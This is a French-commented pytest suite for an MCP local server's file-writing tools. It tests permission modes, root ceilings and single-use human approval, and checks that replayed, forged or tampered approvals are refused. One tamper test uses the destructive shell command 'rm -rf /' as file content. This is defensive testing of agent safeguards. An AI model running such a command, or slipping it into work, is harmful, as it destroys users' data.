"""Écritures `fs` du serveur `local` (lot AY-2, étape 1) : modes et plafonds
(C1, C2, C4, C9), approbation par élicitation à usage unique (C3, Q1),
write/edit/move/delete (C6) et leur diff (C7), instantanés (§ 7).

Les appels passent par le VRAI proxy sur un vrai uvicorn (port éphémère), en
2026-07-28 (InputRequiredResult puis rejeu) et en legacy (requête en cours
d'appel) : le relais MRTR, le scellement du state et le `_meta` de la
question ne se prouvent pas en inprocess."""
import base64
import json
import os
import stat
import shutil
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Any

import pytest

_ROOT = Path(__file__).parent.parent
_SERVERS = _ROOT / "servers"
for p in (_ROOT, _SERVERS):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

import mcp.types as types  # noqa: E402
from mcp.client import Client  # noqa: E402
from mcp.client.streamable_http import streamable_http_client  # noqa: E402
from mcp.shared.exceptions import MCPError  # noqa: E402

import mcp_local  # noqa: E402
from mcp_local import approval as approval_mod  # noqa: E402
from mcp_local import checkpoints as cp_mod  # noqa: E402
from mcp_local import modes  # noqa: E402
from mcp_proxy.app import build_app  # noqa: E402
from mcp_proxy.config import build_upstreams  # noqa: E402
from mcp_proxy.server import build_proxy_server  # noqa: E402
from tests import paired  # noqa: E402
from tests.proxy_client import _single_cause  # noqa: E402

GIT = shutil.which("git")
needs_git = pytest.mark.skipif(GIT is None, reason="git absent")
needs_symlinks = pytest.mark.skipif(sys.platform == "win32", reason="liens symboliques")
MISSING_CAPABILITY = -32021


@pytest.fixture(autouse=True)
def isolated(tmp_path, monkeypatch):
    empty = tmp_path / "gitconfig"
    empty.write_bytes(b"")
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(empty))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for var in ("AUTHOR", "COMMITTER"):
        monkeypatch.setenv(f"GIT_{var}_NAME", "Test")
        monkeypatch.setenv(f"GIT_{var}_EMAIL", "test@example.invalid")
    monkeypatch.setenv("MIAOU_LOCAL_STATE_DIR", str(tmp_path / "state"))


def git(cwd: Path, *args: str) -> str:
    return subprocess.run([GIT, "-C", str(cwd), *args], check=True, capture_output=True, text=True).stdout


def real(p: Path) -> str:
    return mcp_local.show(os.path.realpath(p))


@pytest.fixture
def root(tmp_path):
    r = tmp_path / "proj"
    r.mkdir()
    (r / "a.txt").write_bytes(b"un\ndeux\ntrois\n")
    return r


def _serve(config: dict):
    import uvicorn

    upstreams = build_upstreams({"mcpServers": {"local": {"type": "inprocess", "module": "mcp_local", "config": config}}})
    pairing = paired.pairing()
    server = build_proxy_server(upstreams, {}, pairing=pairing)
    app = build_app(server, upstreams, pairing=pairing)
    uv = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=0, log_level="warning"))
    thread = threading.Thread(target=uv.run, daemon=True)
    thread.start()
    deadline = time.monotonic() + 15
    while not uv.started:
        assert time.monotonic() < deadline, "uvicorn n'a pas démarré"
        time.sleep(0.02)
    port = uv.servers[0].sockets[0].getsockname()[1]
    return uv, thread, f"http://127.0.0.1:{port}/mcp"


@pytest.fixture
def serve():
    started = []

    def start(*roots: Path, ceiling: str = "unrestricted", **extra) -> str:
        config = {"roots": [{"path": str(r), "ceiling": ceiling} for r in roots], **extra}
        uv, thread, url = _serve(config)
        started.append((uv, thread))
        return url

    yield start
    for uv, thread in started:
        uv.should_exit = True
        thread.join(timeout=10)


async def _accept(context, params):
    return types.ElicitResult(action="accept", content={"decision": "once"})


def _client(url: str, mode: str = "2026-07-28", callback=_accept) -> Client:
    kwargs = {"elicitation_callback": callback} if callback is not None else {}
    return Client(paired.transport(url), mode=mode, cache=None, **kwargs)


async def _unwrap(coro):
    try:
        return await coro
    except BaseExceptionGroup as group:
        cause = _single_cause(group)
        if cause is None:
            raise
        raise cause from None


def meta(mode: str | None = None, conversation: str = "conv-1", **extra) -> dict:
    block: dict[str, Any] = {"conversation": conversation, **extra}
    if mode is not None:
        block["mode"] = mode
    return {"miaou/local": block}


def text(result) -> str:
    return result.content[0].text


def sha(path: Path) -> str:
    import hashlib

    return hashlib.sha256(path.read_bytes()).hexdigest()


def answer(first: types.InputRequiredResult, decision: str = "once") -> dict:
    key = next(iter(first.input_requests))
    return {key: types.ElicitResult(action="accept", content={"decision": decision})}


# ---------------------------------------------------------------------------
# Modes : pur
# ---------------------------------------------------------------------------


def test_parse_meta_absent_unknown_and_grants():
    assert modes.parse_meta(None).mode == "ask"  # C2
    assert modes.parse_meta({}).mode == "ask"
    assert modes.parse_meta({"miaou/local": {}}).mode == "ask"
    assert modes.parse_meta({"miaou/local": {"mode": "yolo"}}).mode == "read-only"  # C1
    assert modes.parse_meta({"miaou/local": "ask"}).mode == "read-only"
    assert modes.parse_meta({"miaou/local": {"mode": 3}}).mode == "read-only"
    m = modes.parse_meta({"miaou/local": {"mode": "accept-edits", "grants": [
        {"tool": "git_commit"}, {"tool": "git_push"}, {"tool": "git_clone"}, {"tool": "write"}, "x"]}})
    assert m.grants == frozenset({"git_commit"})  # jamais push ni clone (R2, C5)


def test_conversation_slug_is_ref_safe():
    assert modes.conversation_slug("conv-1") == "conv-1"
    assert modes.conversation_slug(None) == modes.NO_CONVERSATION
    for raw in ("a/b", "../x", "x.lock", "é", "a" * 65, "-x", "a b"):
        slug = modes.conversation_slug(raw)
        assert slug.startswith("h-") and slug.replace("-", "").isalnum()
    assert modes.conversation_slug("a/b") != modes.conversation_slug("a_b")


@pytest.mark.parametrize("mode,fs,git_local,remote", [
    ("read-only", "refuse", "refuse", "refuse"),
    ("ask", "ask", "ask", "ask"),
    ("accept-edits", "free", "ask", "ask"),
    ("sandboxed", "free", "free", "ask"),
    ("unrestricted", "free", "free", "ask"),
])
def test_grid(mode, fs, git_local, remote):
    m = modes.CallMeta(mode, mode, "c")
    assert modes.decide(m, "write", modes.FS, [], True).action == fs
    assert modes.decide(m, "git_commit", modes.GIT, [], True).action == git_local
    assert modes.decide(m, "git_push", modes.REMOTE, [], True).action == remote


def test_effective_is_the_most_restrictive():
    m = modes.CallMeta("unrestricted", "unrestricted", "c")
    assert modes.effective(m, [("/a", "accept-edits"), ("/b", "ask")], True) == ("ask", "plafond:/b")
    assert modes.effective(m, [], False) == ("sandboxed", "config")
    low = modes.CallMeta("ask", "ask", "c")
    assert modes.effective(low, [("/a", "ask")], True) == ("ask", "conversation")


def test_refusal_texts_name_mode_and_source():
    m = modes.CallMeta("read-only", "read-only", "c")
    v = modes.decide(m, "write", modes.FS, [], True)
    assert "conversation" in v.reason and "read-only" in v.reason
    m = modes.CallMeta("ask", "ask", "c")
    v = modes.decide(m, "write", modes.FS, [("/r", "read-only")], True)
    assert "/r" in v.reason and "plafonnée" in v.reason
    unknown = modes.parse_meta({"miaou/local": {"mode": "yolo"}})
    assert "yolo" in modes.decide(unknown, "write", modes.FS, [], True).reason
    for text_ in (v.reason,):
        assert "changer" not in text_ and "mode ask" not in text_  # R5 : n'invite pas à changer


def test_grant_frees_git_but_never_push():
    m = modes.CallMeta("ask", "ask", "c", frozenset({"git_commit"}))
    assert modes.decide(m, "git_commit", modes.GIT, [], True).action == "free"
    assert modes.decide(m, "git_add", modes.GIT, [], True).action == "ask"
    ro = modes.CallMeta("read-only", "read-only", "c", frozenset({"git_commit"}))
    assert modes.decide(ro, "git_commit", modes.GIT, [], True).action == "refuse"


def test_status_modes_and_max_mode(tmp_path):
    a, b = tmp_path / "a", tmp_path / "b"
    a.mkdir()
    b.mkdir()
    server = mcp_local.LocalServer({"roots": [{"path": str(a), "ceiling": "unrestricted"},
                                              {"path": str(b), "ceiling": "read-only"}],
                                    "dangerous_modes": False})
    status = server.status()
    assert status["modes"] == ["read-only", "ask", "accept-edits", "sandboxed"]
    assert [r["max_mode"] for r in status["roots"]] == ["sandboxed", "read-only"]
    server = mcp_local.LocalServer({"roots": [{"path": str(a), "ceiling": "unrestricted"}]})
    assert server.status()["modes"] == list(mcp_local.config.MODES)
    assert server.status()["roots"][0]["max_mode"] == "unrestricted"


def test_checkpoint_days_config(tmp_path):
    for bad in (0, -1, "30", True, 99999):
        with pytest.raises(mcp_local.LocalConfigError):
            mcp_local.LocalServer({"roots": [{"path": str(tmp_path)}], "checkpoint_days": bad})


# ---------------------------------------------------------------------------
# Dépendances à des privés du SDK (C3) : ce test casse s'ils changent
# ---------------------------------------------------------------------------


def test_sdk_private_render_and_digest_still_carry_the_meta():
    from mcp.server.mcpserver import resolve

    approval_mod.install()
    assert resolve._render_request.__name__ == "_render_with_meta"
    marker = approval_mod.MetaElicit("m", approval_mod.ApproveOnce, approval_mod.question_meta("n1", tool="write"))
    request = resolve._render_request(marker)
    wire = request.model_dump(mode="json", by_alias=True, exclude_none=True)
    assert wire["params"]["_meta"] == {"miaou/local": {"approval": "n1", "tool": "write"}}
    assert wire["params"]["requestedSchema"]["properties"]["decision"]["enum"] == ["once", "refuse"]
    other = approval_mod.MetaElicit("m", approval_mod.ApproveOnce, approval_mod.question_meta("n2", tool="write"))
    assert approval_mod.question_digest(marker) != approval_mod.question_digest(other)
    plain = resolve.Elicit("m", approval_mod.ApproveOnce)
    assert "_meta" not in resolve._render_request(plain).model_dump(by_alias=True, exclude_none=True)["params"]
    # Format de l'état que le registre relit (`asked`).
    state = resolve._encode_state({}, {"k": approval_mod.question_digest(marker)})
    assert approval_mod._asked_digests(state) == [approval_mod.question_digest(marker)]


# ---------------------------------------------------------------------------
# Approbation, de bout en bout
# ---------------------------------------------------------------------------


async def test_ask_mode_question_then_once(serve, root):
    url = serve(root)
    target = root / "new" / "b.txt"

    async def scenario():
        async with _client(url) as c:
            args = {"path": str(target), "content": "bonjour\n"}
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            assert isinstance(first, types.InputRequiredResult)
            request = next(iter(first.input_requests.values()))
            msg = request.params.message
            assert real(root / "new") + "/b.txt" in msg or str(target) in msg
            assert "sha256:" in msg and "+bonjour" in msg and "serveur local" not in msg
            # Le `_meta` de la question (nonce) n'atteint pas le fil en
            # 2026-07-28 : le schéma de l'élicitation embarquée n'en a pas.
            assert request.params.meta is None
            assert request.params.requested_schema["properties"]["decision"]["enum"] == ["once", "refuse"]
            assert not target.exists()
            done = await c.session.call_tool(
                "local__write", args, meta=meta("ask"), input_responses=answer(first),
                request_state=first.request_state, allow_input_required=True,
            )
            assert isinstance(done, types.CallToolResult) and not done.is_error, done
            return done
    done = await _unwrap(scenario())
    assert target.read_bytes() == b"bonjour\n"
    assert "Créé" in text(done) and "sha256:" in text(done)
    block = done.meta["miaou/local"]
    assert "+bonjour" in block["diff"] and block["checkpoint"].startswith("v1.")
    assert block["paths"] == [real(target)]


async def test_approval_is_single_use(serve, root):
    """Q1 : le rejeu de la requête approuvée (même state, même réponse) ne
    ré-exécute pas l'outil : la question est reposée."""
    url = serve(root)
    target = root / "log.txt"
    args = {"path": str(target), "content": "x\n"}

    async def scenario():
        async with _client(url) as c:
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            kwargs = dict(meta=meta("ask"), input_responses=answer(first), request_state=first.request_state,
                          allow_input_required=True)
            done = await c.session.call_tool("local__write", args, **kwargs)
            assert isinstance(done, types.CallToolResult) and not done.is_error
            target.unlink()
            replay = await c.session.call_tool("local__write", args, **kwargs)
            return replay
    replay = await _unwrap(scenario())
    assert isinstance(replay, types.InputRequiredResult)
    assert not target.exists()


async def test_two_legitimate_approvals_of_the_same_gesture(serve, root):
    url = serve(root)
    target = root / "log.txt"
    args = {"path": str(target), "content": "x\n"}

    async def scenario():
        async with _client(url) as c:
            for _ in range(2):
                result = await c.call_tool("local__write", args, meta=meta("ask"))
                assert not result.is_error, result
                target.unlink()
    await _unwrap(scenario())


async def test_question_repeated_when_the_file_changes_between_rounds(serve, root):
    url = serve(root)
    f = root / "a.txt"
    args = {"path": str(f), "content": "nouveau\n", "expected_sha256": sha(f)}

    async def scenario():
        async with _client(url) as c:
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            f.write_bytes(b"un\ndeux\ntrois\n")  # mêmes octets : même question
            second = await c.session.call_tool(
                "local__write", args, meta=meta("ask"), input_responses=answer(first),
                request_state=first.request_state, allow_input_required=True)
            assert isinstance(second, types.CallToolResult) and not second.is_error
    await _unwrap(scenario())
    assert f.read_bytes() == b"nouveau\n"


async def test_file_changed_after_question_is_refused(serve, root):
    url = serve(root)
    f = root / "a.txt"
    args = {"path": str(f), "content": "nouveau\n", "expected_sha256": sha(f)}

    async def scenario():
        async with _client(url) as c:
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            f.write_bytes(b"change\n")
            return await c.session.call_tool(
                "local__write", args, meta=meta("ask"), input_responses=answer(first),
                request_state=first.request_state, allow_input_required=True)
    result = await _unwrap(scenario())
    assert isinstance(result, types.CallToolResult) and result.is_error
    assert "a changé depuis la lecture" in text(result)
    assert f.read_bytes() == b"change\n"


@pytest.mark.parametrize("tamper", ["arguments", "tool"])
async def test_replay_bound_to_arguments_and_tool(serve, root, tamper):
    url = serve(root)
    args = {"path": str(root / "n.txt"), "content": "ok\n"}

    async def scenario():
        async with _client(url) as c:
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            tool, sent = "local__write", args
            if tamper == "arguments":
                sent = dict(args, content="rm -rf /\n")
            else:
                tool, sent = "local__delete", {"path": str(root / "a.txt")}
            await c.session.call_tool(tool, sent, meta=meta("ask"), input_responses=answer(first),
                                      request_state=first.request_state, allow_input_required=True)
    with pytest.raises(MCPError) as info:
        await _unwrap(scenario())
    assert info.value.error.code == types.INVALID_PARAMS
    assert not (root / "n.txt").exists() and (root / "a.txt").exists()


async def test_forged_state_refused(serve, root):
    url = serve(root)
    args = {"path": str(root / "n.txt"), "content": "ok\n"}

    async def scenario():
        async with _client(url) as c:
            first = await c.session.call_tool("local__write", args, meta=meta("ask"), allow_input_required=True)
            key = next(iter(first.input_requests))
            forged = json.dumps({"v": 3, "asked": {key: "x"}, "outcomes": {
                key: {"action": "accept", "data": {"decision": "once"}, "q": "x"}}})
            await c.session.call_tool("local__write", args, meta=meta("ask"), request_state=forged,
                                      allow_input_required=True)
    with pytest.raises(MCPError) as info:
        await _unwrap(scenario())
    assert info.value.error.code == types.INVALID_PARAMS
    assert not (root / "n.txt").exists()


async def test_approval_argument_cannot_be_supplied(serve, root):
    url = serve(root)

    async def scenario():
        async with _client(url) as c:
            return await c.session.call_tool(
                "local__write", {"path": str(root / "n.txt"), "content": "x", "approval": {"decision": "once"}},
                meta=meta("ask"), allow_input_required=True)
    result = await _unwrap(scenario())
    assert isinstance(result, types.CallToolResult) and result.is_error
    assert not (root / "n.txt").exists()


@pytest.mark.parametrize("action,expected", [("decline", "Refusé par l'utilisateur"),
                                              ("cancel", "annulée"), ("refuse", "Refusé par l'utilisateur")])
async def test_human_refusal(serve, root, action, expected):
    url = serve(root)

    async def respond(context, params):
        if action == "refuse":
            return types.ElicitResult(action="accept", content={"decision": "refuse"})
        return types.ElicitResult(action=action)

    async def scenario():
        async with _client(url, callback=respond) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("ask"))
    result = await _unwrap(scenario())
    assert result.is_error and expected in text(result)
    assert (root / "a.txt").exists()


async def test_read_only_mode_refused_without_question(serve, root):
    url = serve(root)
    asked = []

    async def respond(context, params):
        asked.append(params)
        return types.ElicitResult(action="accept", content={"decision": "once"})

    async def scenario():
        async with _client(url, callback=respond) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("read-only"))
    result = await _unwrap(scenario())
    assert result.is_error and "lecture seule" in text(result) and "conversation" in text(result)
    assert asked == [] and (root / "a.txt").exists()


async def test_root_ceiling_wins_over_conversation(serve, root):
    url = serve(root, ceiling="read-only")

    async def scenario():
        async with _client(url) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("unrestricted"))
    result = await _unwrap(scenario())
    assert result.is_error and real(root) in text(result) and "plafonnée" in text(result)
    assert (root / "a.txt").exists()


async def test_ceiling_ask_forces_a_question(serve, root):
    url = serve(root, ceiling="ask")
    asked = []

    async def respond(context, params):
        asked.append(params.message)
        return types.ElicitResult(action="accept", content={"decision": "once"})

    async def scenario():
        async with _client(url, callback=respond) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("unrestricted"))
    result = await _unwrap(scenario())
    assert not result.is_error and len(asked) == 1 and not (root / "a.txt").exists()


async def test_accept_edits_writes_without_question(serve, root):
    url = serve(root)

    async def scenario():
        async with _client(url, callback=None) as c:
            return await c.call_tool("local__write", {"path": str(root / "z.txt"), "content": "z"},
                                     meta=meta("accept-edits"))
    result = await _unwrap(scenario())
    assert not result.is_error and (root / "z.txt").read_bytes() == b"z"


async def test_result_meta_names_the_mode_the_write_ran_under(serve, root, tmp_path):
    """MIAOU marque « tout accepté » d'après le mode effectif du résultat, pas
    d'après celui qu'il a envoyé : un plafond de racine l'abaisse."""
    r = await call(serve(root), "write", {"path": str(root / "neuf.txt"), "content": "a"}, "unrestricted")
    assert not r.is_error and r.meta["miaou/local"]["mode"] == "unrestricted"
    capped = tmp_path / "capped"
    capped.mkdir()
    r = await call(serve(capped, ceiling="accept-edits"), "write",
                   {"path": str(capped / "b.txt"), "content": "b"}, "unrestricted")
    assert not r.is_error and r.meta["miaou/local"]["mode"] == "accept-edits"


async def test_move_takes_the_most_restrictive_root(serve, tmp_path, root):
    other = tmp_path / "other"
    other.mkdir()
    config = {"roots": [{"path": str(root), "ceiling": "unrestricted"}, {"path": str(other), "ceiling": "read-only"}]}
    uv, thread, url = _serve(config)
    try:
        async def scenario():
            async with _client(url) as c:
                return await c.call_tool("local__move", {"source": str(root / "a.txt"), "target": str(other / "a.txt")},
                                         meta=meta("unrestricted"))
        result = await _unwrap(scenario())
    finally:
        uv.should_exit = True
        thread.join(timeout=10)
    assert result.is_error and "plafonnée" in text(result)
    assert (root / "a.txt").exists() and not (other / "a.txt").exists()


async def test_absent_mode_is_refused(serve, root):
    """Relecture A2 : sans mode (`_meta` absent, ou bloc sans `mode`), refus
    clair sans question — « absent = ask » faisait passer une conversation en
    lecture seule à « Demander » quand MIAOU perdait son statut. Les lectures
    restent servies."""
    url = serve(root)

    async def scenario(meta_arg):
        async with _client(url, callback=None) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta_arg)
    for meta_arg in (None, {"miaou/local": {"conversation": "c"}}):
        result = await _unwrap(scenario(meta_arg))
        assert result.is_error and "sans le mode de la conversation" in result.content[0].text, meta_arg
    assert (root / "a.txt").exists()

    async def read():
        async with _client(url, callback=None) as c:
            return await c.call_tool("local__read", {"path": str(root / "a.txt")})
    assert not (await _unwrap(read())).is_error


async def test_absent_mode_is_refused_before_any_plan(root, tmp_path, monkeypatch):
    """Seconde relecture, n° 21 : « refus AVANT tout calcul » était faux, les
    résolveurs `gate_*` calculaient le plan (lecture, `git diff`, `write-tree`)
    avant de lire le mode. Chaque outil soumis au mode, appelé sans `_meta`,
    est refusé sans qu'aucun plan soit calculé."""
    planned: list[str] = []

    def spy(name):
        async def boom(self, fn, *args):
            planned.append(name)
            raise AssertionError("plan calculé sans mode")
        return boom
    monkeypatch.setattr(mcp_local.LocalServer, "_plan", spy("fs"))
    monkeypatch.setattr(mcp_local.LocalServer, "_gplan", spy("git"))
    families = {"fs": True, "git": GIT is not None, "shell": False}
    config = {"roots": [{"path": str(root), "ceiling": "unrestricted"}], "families": families}
    p = str(root / "a.txt")
    calls = [("write", {"path": p, "content": "x"}), ("edit", {"path": p, "edits": [{"old": "un", "new": "1"}],
             "expected_sha256": "0" * 64}), ("move", {"source": p, "target": str(root / "b.txt")}),
             ("delete", {"path": p})]
    if GIT is not None:
        calls += [("git_init", {"path": str(root)}), ("git_add", {"path": str(root), "paths": ["a.txt"]}),
                  ("git_commit", {"path": str(root), "message": "m"}),
                  ("git_switch", {"path": str(root), "branch": "b", "create": True}),
                  ("git_restore", {"path": str(root), "paths": ["a.txt"], "staged": False}),
                  ("git_push", {"path": str(root), "remote": None, "branch": None}),
                  ("git_clone", {"url": "https://example.org/r.git", "path": str(tmp_path / "c")})]

    async def scenario():
        out = []
        async with Client(mcp_local.LocalServer(config).mcp, mode="2026-07-28") as c:
            for tool, args in calls:
                out.append((tool, await c.call_tool(tool, args)))
        return out
    for tool, r in await _unwrap(scenario()):
        assert r.is_error and text(r).endswith(mcp_local.ABSENT_REFUSAL), (tool, text(r))
    assert planned == []
    assert (root / "a.txt").read_bytes() == b"un\ndeux\ntrois\n"


async def test_unknown_mode_is_read_only(serve, root):
    url = serve(root)

    async def scenario():
        async with _client(url) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("yolo"))
    result = await _unwrap(scenario())
    assert result.is_error and "yolo" in text(result)
    assert (root / "a.txt").exists()


async def test_legacy_client_is_refused_any_question(serve, root):
    """Relecture A8 : en legacy, la question est une requête en cours d'appel
    et le corps recalcule son geste après la réponse (exécuté ≠ approuvé). Une
    décision `ask` y est refusée sans question ; un geste libre reste servi."""
    url = serve(root)
    seen = []

    async def respond(context, params):
        seen.append(params)
        return types.ElicitResult(action="accept", content={"decision": "once"})

    async def scenario(mode, name):
        async with _client(url, mode="legacy", callback=respond) as c:
            return await c.call_tool("local__write", {"path": str(root / name), "content": "legacy\n"},
                                     meta=meta(mode))
    result = await _unwrap(scenario("ask", "l.txt"))
    assert result.is_error and "qu'à MIAOU (protocole MCP 2026-07-28)" in text(result)
    assert seen == [] and not (root / "l.txt").exists()
    free = await _unwrap(scenario("unrestricted", "f.txt"))
    assert not free.is_error and (root / "f.txt").read_bytes() == b"legacy\n"


async def test_legacy_without_capability(serve, root):
    url = serve(root)

    async def scenario():
        async with _client(url, mode="legacy", callback=None) as c:
            return await c.call_tool("local__delete", {"path": str(root / "a.txt")}, meta=meta("ask"))
    result = await _unwrap(scenario())
    assert result.is_error and "qu'à MIAOU" in text(result)
    assert (root / "a.txt").exists()


# ---------------------------------------------------------------------------
# Opérations (mode libre)
# ---------------------------------------------------------------------------


async def call(url: str, tool: str, args: dict, mode: str = "unrestricted", conversation: str = "conv-1"):
    async def scenario():
        async with _client(url, callback=None) as c:
            return await c.call_tool(f"local__{tool}", args, meta=meta(mode, conversation))
    return await _unwrap(scenario())


async def test_write_existing_requires_the_read_sha(serve, root):
    url = serve(root)
    f = root / "a.txt"
    r = await call(url, "write", {"path": str(f), "content": "x"})
    assert r.is_error and "expected_sha256 requis" in text(r)
    r = await call(url, "write", {"path": str(f), "content": "x", "expected_sha256": "0" * 64})
    assert r.is_error and "a changé depuis la lecture" in text(r)
    r = await call(url, "write", {"path": str(f), "content": "x", "expected_sha256": "sha256:" + sha(f)})
    assert not r.is_error and f.read_bytes() == b"x"
    r = await call(url, "write", {"path": str(root / "absent.txt"), "content": "x", "expected_sha256": "0" * 64})
    assert r.is_error and "introuvable" in text(r)


async def test_write_returns_the_new_sha_for_chaining(serve, root):
    url = serve(root)
    f = root / "c.txt"
    r = await call(url, "write", {"path": str(f), "content": "v1\n"})
    new = text(r).split("sha256:")[1].split()[0]
    assert new == sha(f)
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "v1", "new": "v2"}], "expected_sha256": new})
    assert not r.is_error and f.read_bytes() == b"v2\n"


@needs_symlinks
async def test_write_preserves_the_mode(serve, root):
    url = serve(root)
    f = root / "run.sh"
    f.write_bytes(b"#!/bin/sh\n")
    f.chmod(0o755)
    r = await call(url, "write", {"path": str(f), "content": "#!/bin/sh\necho\n", "expected_sha256": sha(f)})
    assert not r.is_error and (f.stat().st_mode & 0o777) == 0o755


@pytest.mark.skipif(sys.platform == "win32", reason="droits POSIX")
async def test_new_file_gets_the_mode_of_a_plain_open(serve, root):
    """Relecture S2-8 : un fichier CRÉÉ par `write` gardait le 0600 du
    temporaire de `mkstemp` ; il prend celui d'un `open` ordinaire."""
    url = serve(root)
    witness = root / "temoin.txt"
    witness.write_bytes(b"x\n")
    f = root / "neuf.txt"
    r = await call(url, "write", {"path": str(f), "content": "neuf\n"})
    assert not r.is_error, text(r)
    assert (f.stat().st_mode & 0o777) == (witness.stat().st_mode & 0o777) != 0o600


async def test_edit_unique_occurrence(serve, root):
    url = serve(root)
    f = root / "a.txt"
    f.write_bytes(b"x = 1\nx = 1\n")
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "x = 1", "new": "x = 2"}], "expected_sha256": sha(f)})
    assert r.is_error and "2 fois" in text(r)
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "y", "new": "z"}], "expected_sha256": sha(f)})
    assert r.is_error and "introuvable" in text(r)
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "1\tx = 1", "new": "z"}], "expected_sha256": sha(f)})
    assert r.is_error and "numéros de ligne" in text(r)
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "x = 1\nx", "new": "x = 1\ny"}], "expected_sha256": sha(f)})
    assert not r.is_error and f.read_bytes() == b"x = 1\ny = 1\n"
    assert "-x = 1" in r.meta["miaou/local"]["diff"] and "+y = 1" in r.meta["miaou/local"]["diff"]


async def test_edit_keeps_crlf_bom_and_latin1(serve, root):
    url = serve(root)
    f = root / "w.txt"
    f.write_bytes(b"\xef\xbb\xbfun\r\ndeux\r\n")
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "un\ndeux", "new": "un\ntrois"}], "expected_sha256": sha(f)})
    assert not r.is_error, text(r)
    assert f.read_bytes() == b"\xef\xbb\xbfun\r\ntrois\r\n"
    g = root / "l1.txt"
    g.write_bytes("café\n".encode("latin-1"))
    r = await call(url, "edit", {"path": str(g), "edits": [{"old": "café", "new": "thé"}], "expected_sha256": sha(g)})
    assert not r.is_error and g.read_bytes() == "thé\n".encode("latin-1")
    r = await call(url, "edit", {"path": str(g), "edits": [{"old": "thé", "new": "茶"}], "expected_sha256": sha(g)})
    assert r.is_error and "latin-1" in text(r)


async def test_edit_refuses_binary(serve, root):
    url = serve(root)
    f = root / "b.bin"
    f.write_bytes(b"\x00\x01abc")
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "abc", "new": "d"}], "expected_sha256": sha(f)})
    assert r.is_error and "binaire" in text(r)


async def test_edit_list_applies_every_entry_in_one_write(serve, root):
    """`edits` : plusieurs remplacements, une empreinte, un plan, un diff."""
    url = serve(root)
    f = root / "s.py"
    f.write_bytes(b"DEBUG = True\nHOST = 'h'\nPORT = 8080\n\nTIMEOUT = 30\n")
    r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f), "edits": [
        {"old": "TIMEOUT = 30", "new": "TIMEOUT = 45"},   # dans le désordre : l'ordre ne compte pas
        {"old": "DEBUG = True", "new": "DEBUG = False"},
        {"old": "PORT = 8080\n\n", "new": "PORT = 9000\n"},
    ]})
    assert not r.is_error, text(r)
    assert f.read_bytes() == b"DEBUG = False\nHOST = 'h'\nPORT = 9000\nTIMEOUT = 45\n"
    diff = r.meta["miaou/local"]["diff"]
    assert all(x in diff for x in ("+DEBUG = False", "+PORT = 9000", "+TIMEOUT = 45"))
    assert sha(f) in text(r)


async def test_edit_list_judges_each_old_against_the_text_read(serve, root):
    """Chaque old est cherché dans le texte LU : un old que seul le new d'une
    autre entrée ferait apparaître est introuvable, et rien n'est écrit."""
    url = serve(root)
    f = root / "c.txt"
    before = b"alpha\nbeta\nbeta\n"
    f.write_bytes(before)
    cases = [
        ([{"old": "alpha", "new": "gamma"}, {"old": "gamma", "new": "delta"}], "edits[1] : old introuvable"),
        ([{"old": "alpha", "new": "A"}, {"old": "beta", "new": "B"}], "edits[1] : old apparaît 2 fois"),
        ([{"old": "alpha\nbeta", "new": "x"}, {"old": "a\nbeta\nbeta", "new": "y"}], "se chevauchent"),
        ([{"old": "alpha", "new": "alpha"}], "edits[0] : old et new identiques"),
        ([{"old": "", "new": "x"}], "edits[0] : old vide"),
        ([], "edits vide"),
        ([{"old": "alpha", "new": "x"}] * 51, "50 au plus"),
    ]
    for edits, want in cases:
        r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f), "edits": edits})
        assert r.is_error and want in text(r), (edits[:2], text(r))
        assert f.read_bytes() == before
    # Plus de forme old/new à côté de la liste : refusée comme argument inconnu.
    r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f), "old": "alpha", "new": "x"})
    assert r.is_error and f.read_bytes() == before
    r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f),
                                 "edits": [{"old": "alpha", "new": "x", "line": 1}]})
    assert r.is_error and f.read_bytes() == before
    # Contigus sans chevauchement : admis.
    r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f),
                                 "edits": [{"old": "alpha\n", "new": "A\n"}, {"old": "beta\nbeta", "new": "B"}]})
    assert not r.is_error and f.read_bytes() == b"A\nB\n"


async def test_edit_list_keeps_crlf(serve, root):
    url = serve(root)
    f = root / "w.txt"
    f.write_bytes(b"un\r\ndeux\r\ntrois\r\n")
    r = await call(url, "edit", {"path": str(f), "expected_sha256": sha(f), "edits": [
        {"old": "un\r\ndeux", "new": "1\n2"}, {"old": "trois", "new": "3"}]})
    assert not r.is_error, text(r)
    assert f.read_bytes() == b"1\r\n2\r\n3\r\n"


async def test_move_and_delete(serve, root):
    url = serve(root)
    r = await call(url, "move", {"source": str(root / "a.txt"), "target": str(root / "d" / "e.txt")})
    assert not r.is_error and (root / "d" / "e.txt").exists() and not (root / "a.txt").exists()
    (root / "x.txt").write_bytes(b"x")
    r = await call(url, "move", {"source": str(root / "x.txt"), "target": str(root / "d" / "e.txt")})
    assert r.is_error and "existe" in text(r)
    r = await call(url, "delete", {"path": str(root / "d")})
    assert r.is_error and "dossier" in text(r)
